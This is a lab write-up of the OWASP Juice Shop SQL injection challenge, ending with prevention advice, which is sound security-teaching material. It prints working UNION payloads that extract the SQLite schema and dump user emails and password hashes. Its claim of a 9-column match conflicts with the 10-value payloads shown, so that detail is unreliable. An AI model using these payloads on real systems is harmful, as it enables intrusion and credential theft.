# OWASP Juice Shop — Database Schema (SQL Injection)

**Challenge:** Database Schema  
**Difficulty:** ★★☆☆☆  
**Category:** Injection  
**Date Completed:** 10 December 2026  
**Status:** Solved

---

## Goal of the Challenge

Exfiltrate the entire database schema definition using SQL Injection.

---

## Discovered Vulnerability

**UNION-based SQL Injection** in the product search endpoint:

```
GET /rest/products/search?q=<payload>
```

The `q` parameter is concatenated directly into a SQL query without sanitization.

---

## HTTP Request Analysis

### Finding the number of columns

When the number of columns does not match, SQLite returns an error:

```
500 Error: SQLITE_ERROR: SELECTs to the left and right of UNION do not have the same number of result columns
```

Successful payload that matches column count (9 columns in this case):

```http
GET /rest/products/search?q=test')) UNION SELECT sql,2,3,4,5,6,7,8,9,10 FROM sqlite_master--
```

### Extracting the schema

```http
GET /rest/products/search?q=test')) UNION SELECT sql,2,3,4,5,6,7,8,9,10 FROM sqlite_master--
```

The response contains the full `CREATE TABLE` statements from `sqlite_master`.

### Extracting users (bonus)

```http
GET /rest/products/search?q=test')) UNION SELECT id,email,password,4,5,6,7,8,9,10 FROM Users--
```

Returns list of users with email and password hashes.

---

## Explanation of the SQL Query

Original query (simplified):

```sql
SELECT * FROM Products WHERE name LIKE '%<user_input>%'
```

After injection with proper column count:

```sql
SELECT * FROM Products WHERE name LIKE '%test') 
UNION SELECT sql,2,3,4,5,6,7,8,9,10 FROM sqlite_master--%'
```

**Key points:**

- `'))` closes the original string and parenthesis
- `UNION SELECT` appends attacker-controlled data
- `sqlite_master` is the SQLite system table that stores schema definitions
- Matching the exact number of columns is required for UNION to succeed

---

## Result of Exploitation

- Full database schema extracted (all `CREATE TABLE` statements)
- Challenge **Database Schema** marked as solved
- Bonus: extracted user emails + password hashes (used later for Login Jim)

---

## Screenshots

### Challenge solved

![Challenge solved](01-challenge-solved.png)

### Schema extraction via sqlite_master

![Schema extraction](02-schema-extraction.png)

### Column count error

![Column count error](03-column-count-error.png)

### Column mismatch error

![Column mismatch](04-column-mismatch-error.png)

### Users extraction

![Users extraction](05-users-extraction.png)

---

## Prevention Methods

1. **Parameterized queries / Prepared statements** — never concatenate user input into SQL.
2. **Input validation** — reject unexpected characters (`'`, `"`, `;`, `--`, `UNION`, etc.).
3. **Least privilege** — application DB user should not be able to read `sqlite_master` if possible.
4. **Error handling** — never return raw database errors to the client.
5. **WAF** as an additional layer (not primary protection).

---

## Key Takeaways

- UNION-based SQLi requires matching the exact number of columns.
- `sqlite_master` (SQLite) / `information_schema` (MySQL/PostgreSQL) are the usual targets for schema extraction.
- Once schema is known, dumping sensitive tables (Users) becomes trivial.

---

## References

- [OWASP Juice Shop – Database Schema](https://pwning.owasp-juice.shop/companion-guide/latest/part2/injection.html)
- [OWASP – SQL Injection](https://owasp.org/www-community/attacks/SQL_Injection)
